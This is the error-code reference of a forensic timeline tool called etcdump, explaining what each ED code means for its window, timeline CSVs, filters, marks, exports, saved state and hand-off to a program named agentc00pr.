Every failure says what happened with its code first (`ED730_TABLE_NOT_FOUND: timeline '…': …`), in a line across the window or on standard error, and where there is one, the way out as a button: **Read it again** when another program wrote the timeline, **Save again** when a write of marks failed (the marks are kept in the window meanwhile and the status line counts them as not saved).

`etcdump --explain ED783` explains one; `etcdump --codes` and [codes.md](codes.md) list them all. The ones of the window, of the tables and of what is remembered (and `ED003`, of a run that reads evidence with no `-o`):

| Code | When |
|---|---|
| `ED003_CLI_NO_OUTPUT` | no -o was given: name the output folder (it is created when missing) |
| `ED730_TABLE_NOT_FOUND` | the timeline named with --ui-timeline (or opened in the window) does not exist |
| `ED731_TABLE_UNREADABLE` | the timeline exists and cannot be opened (permissions, a lock of another program) |
| `ED732_TABLE_IS_DIRECTORY` | a folder was given where a timeline CSV goes; name the timeline.csv inside the folder etcdump wrote (-o) |
| `ED733_TABLE_EMPTY` | the file has no bytes, or no header line |
| `ED734_TABLE_NOT_ETCDUMP` | the header has 19 columns and they are not etcdump's: this is the timeline of another tool of the family |
| `ED735_TABLE_COLUMN_COUNT` | the header does not have the 19 columns of a timeline |
| `ED736_TABLE_IS_SUMMARY` | the file is a table written from a timeline (--density-out, --areas-out, --rules-out, --users-out, --files-out), given where the timeline itself goes |
| `ED737_TABLE_ROW_COLUMNS` | rows without the 19 columns: left out and counted when some rows are good, an error when none is (the file is damaged or was cut) |
| `ED738_TABLE_READ_FAILED` | reading failed after the file was opened (a disk or network error halfway) |
| `ED739_TABLE_CHANGED_ON_DISK` | another program wrote the timeline after it was read; read it again |
| `ED740_TABLE_TOO_LARGE` | more rows than one table holds (4,294,967,294, or --ui-max-rows); narrow the timeline first with --filter-out |
| `ED741_TABLE_BINARY` | the first line is not text (NUL bytes or not UTF-8): the file is not a CSV |
| `ED742_TABLE_IS_JSON` | the file is the JSON lines output (timeline.jsonl, --json), given where the CSV timeline (timeline.csv) goes |
| `ED743_TABLE_ROW_TIME` | rows whose timestamp is not empty and cannot be read: kept as rows with no time, counted, and left out of any time range |
| `ED744_TABLE_GIVEN_TWICE` | the same timeline was named twice; its rows would be in the table twice |
| `ED745_TABLE_NONE_GIVEN` | an option that works on timelines was given without --ui-timeline |
| `ED746_TABLE_LOAD_CANCELLED` | the reading of a timeline was stopped before its end (another one was opened, the window closed) |
| `ED747_TABLE_MEMORY` | the timelines would take more memory than is free: they are not read (ETCDUMP_UI_MEMORY_CHECK=off reads them whatever the memory; --filter-out writes a smaller timeline first) |
| `ED760_FILTER_UNKNOWN_COLUMN` | --ui-filter names a column the timeline does not have; the message lists the columns |
| `ED761_FILTER_UNTERMINATED_QUOTE` | a quote of the filter is opened and never closed |
| `ED762_FILTER_BAD_NUMBER` | a comparison (size>, hunt_score>=) with something that is not a number |
| `ED763_FILTER_EMPTY_VALUE` | a column with nothing after its `:` or `=`; an empty cell is asked for with `=none` |
| `ED764_FILTER_BAD_OPERATOR` | `>` or `<` on a column that is not a number (only size and hunt_score are), or `^` (a folder and everything under it) on a column that is not path |
| `ED765_FILTER_BAD_TIME` | --ui-from or --ui-to is not a UTC time (YYYY-MM-DD, with HH:MM or HH:MM:SS after it) |
| `ED766_FILTER_TIME_ORDER` | --ui-from is later than --ui-to |
| `ED767_FILTER_BAD_EVENT` | --ui-event (or a line of --ui-events-file) names no row: every field empty, or a time that is not one |
| `ED768_FILTER_EVENTS_FILE` | the file of --ui-events-file cannot be read |
| `ED769_FILTER_BAD_STATE` | `state=` with a word that is not live, vss, deleted or none |
| `ED770_FILTER_BAD_HUNT` | `hunt=` with a word that is not a state of the hunt (significant, candidate, flagged, habitual, none) |
| `ED771_FILTER_BAD_VERDICT` | `verdict=` with a word that is not confirmed, suspicious, benign, marked, unmarked or none |
| `ED772_FILTER_TOO_LONG` | a filter of more than 64 terms or 4096 characters |
| `ED773_FILTER_TIME_COLUMN` | `timestamp` used as a term of --ui-filter: a time range goes in --ui-from and --ui-to |
| `ED774_FILTER_BAD_SEVERITY` | `severity=` with a word that is not high, medium or low (the severity of a rule that fired, as hunt_why says it) |
| `ED780_MARKS_BAD_VERDICT` | --mark with a word that is not confirmed, suspicious, benign or none |
| `ED781_MARKS_NOTE_TOO_LONG` | a note of more than 4000 characters |
| `ED782_MARKS_NOTE_LINE_BREAK` | a note given with --note has a line break: a note is one line of the CSV |
| `ED783_MARKS_FILE_CHANGED` | the row to mark is not where it was when the timeline was read: another program wrote the file. Nothing is written |
| `ED784_MARKS_SAVE_FAILED` | the marks could not be written (disk full, the file locked); the timeline is as it was |
| `ED785_MARKS_READ_ONLY` | the timeline or its folder cannot be written to; in the window the marks are kept until they can be saved |
| `ED786_MARKS_NO_FILTER` | --mark or --note with no filter: marking every row needs --mark-all |
| `ED787_MARKS_NO_ROWS` | no row passes the filters: nothing was marked |
| `ED788_MARKS_TOO_MANY` | more rows pass the filters than --mark-limit allows in one go; nothing was marked |
| `ED789_MARKS_NOTHING_ASKED` | --mark-all or --mark-limit without --mark or --note |
| `ED800_AGENT_NOT_FOUND` | agentc00pr is not where AGENTC00PR_EXE says, nor next to etcdump, nor on the PATH |
| `ED801_AGENT_START_FAILED` | agentc00pr was found and could not be started |
| `ED802_AGENT_REFUSED` | agentc00pr did not take the timeline; its own last line says why |
| `ED803_AGENT_CASE_OPEN_ELSEWHERE` | the case is open in a window of agentc00pr, which is the one that saves it; add the timeline from there |
| `ED804_AGENT_TIMELINE_MISSING` | a timeline to take to agentc00pr does not exist |
| `ED805_AGENT_CASE_NAME` | a new case needs a name and the folder gives none (--agentc00pr-name) |
| `ED806_AGENT_TOO_MANY_ROWS` | more than 2000 rows handed to agentc00pr at once; narrow them or take the whole timeline |
| `ED807_AGENT_EVENTS_WRITE` | the file that names the rows to agentc00pr could not be written in the temporary folder |
| `ED808_AGENT_CASES_FAILED` | agentc00pr could not list its cases (agentc00pr --cases failed) |
| `ED809_AGENT_FOLDER_IS_FILE` | --to-agentc00pr names a file: a case of agentc00pr is a folder |
| `ED810_AGENT_NO_ROWS` | none of the rows named by agentc00pr (--ui-event, --ui-events-file) is in the timelines opened |
| `ED820_WINDOW_NOT_BUILT` | this etcdump was built without the window (--no-default-features); the table options do the same with no window |
| `ED821_WINDOW_PICTURE_NEEDS_SHOT` | --ui-renderer picture opens no window: it needs --ui-shot <PNG> |
| `ED822_WINDOW_SHOT_WRITE` | the picture of --ui-shot could not be written (its folder does not exist, or it names a folder) |
| `ED823_WINDOW_BAD_RENDERER` | --ui-renderer is not glow, software or picture |
| `ED824_WINDOW_OPEN_FAILED` | neither OpenGL nor the CPU renderer could open a window (no display); --ui-renderer picture draws without one |
| `ED825_WINDOW_BAD_VIEW` | --ui-view is not timeline, areas, rules, users or files |
| `ED826_WINDOW_BAD_SHOT_SIZE` | --ui-shot-size is not WIDTHxHEIGHT between 800x500 and 7680x4320, --ui-shot-scale is not between 1 and 3, or --ui-shot-after is not between 0 and 600 |
| `ED827_WINDOW_SHOT_TIMEOUT` | the picture was not taken in fifteen minutes: what was opening did not end |
| `ED828_WINDOW_BAD_COLUMNS` | --ui-columns names a column the timeline does not have |
| `ED829_WINDOW_OPTION_NEEDS_UI` | an option of the window was given without --ui, or rows were chosen and nothing was asked of them |
| `ED830_WINDOW_ROW_NOT_FOUND` | --ui-row names a row the rows shown do not have (rows are counted from 1) |
| `ED831_WINDOW_CONFLICT` | --ui, a table option or --to-agentc00pr together with evidence to read, or with each other |
| `ED832_WINDOW_FELL_BACK` | OpenGL could not open the window: the same command is started again drawn by the CPU (a warning: the window opens) |
| `ED833_WINDOW_SLOW_FRAMES` | frames came slowly for a while: the effects of the window were turned off so it answers at once (a warning; --ui-motion keeps them on) |
| `ED834_WINDOW_START_AGAIN` | OpenGL could not open the window, and etcdump could not be started again drawn by the CPU (--ui-renderer software asks for the CPU from the start) |
| `ED840_EXPORT_WRITE_FAILED` | a table (--filter-out, --density-out, --areas-out, --rules-out, --users-out, --files-out) could not be written |
| `ED841_EXPORT_OVER_INPUT` | an output names one of the timelines being read: it would be overwritten while it is read |
| `ED842_EXPORT_BAD_BUCKET` | --density-bucket is not a span of time (auto, 90s, 15m, 1h, 1d) |
| `ED843_EXPORT_BAD_DEPTH` | --files-depth is not `file` or a number from 1 to 32 |
| `ED860_STATE_CORRUPT` | the file etcdump keeps of a timeline (BASE.etcdump next to it, or the case.agentc00pr of its agentc00pr case) is there and is not a JSON object: it is left as it is and never written over |
| `ED861_STATE_WRITE` | that file could not be written (a folder without write permission, a full disk): what is remembered stays in the window until it closes |
| `ED863_STATE_BUSY` | another program held that file for more than 5 seconds: the change is written at the next one, or when the window closes |
| `ED864_STATE_PART` | --state-part names a part that is not kept of the timeline |
| `ED865_STATE_OTHER` | the file under the name this timeline would use is the one of another timeline: nothing is written to it |
| `ED866_STATE_NO_LOCK` | the folder gives no file locks (a network share): what is kept is written and read back to check it, but two programs saving in the same instant could lose a change (a warning) |
| `ED867_STATE_OPTIONS` | an option of --state given without what it goes with or with something it cannot go with, or --state-out naming a file that exists |
| `ED868_STATE_FILTER_NAME` | the name of a saved filter is empty, longer than 80 characters or has a line break, or --rename-filter gives the name of another saved filter |
| `ED869_STATE_FILTER_NOT_FOUND` | no filter is saved under that name for the timeline (--state <CSV> --list-filters lists them) |
| `ED870_STATE_FILTER_EMPTY` | --save-filter with no filter to save: give --ui-filter, --ui-from or --ui-to with it |
| `ED871_STATE_UNREAD` | one part of what is kept of a timeline is not of the kind this etcdump reads (a value of another type, a word a later etcdump added): that part alone is not used, it is left in the file and written back as found with every writing, and the rest is used (a warning) |

A build without the window (`cargo build --no-default-features`) keeps every command-line option of this page; `--ui` says `ED820_WINDOW_NOT_BUILT`.
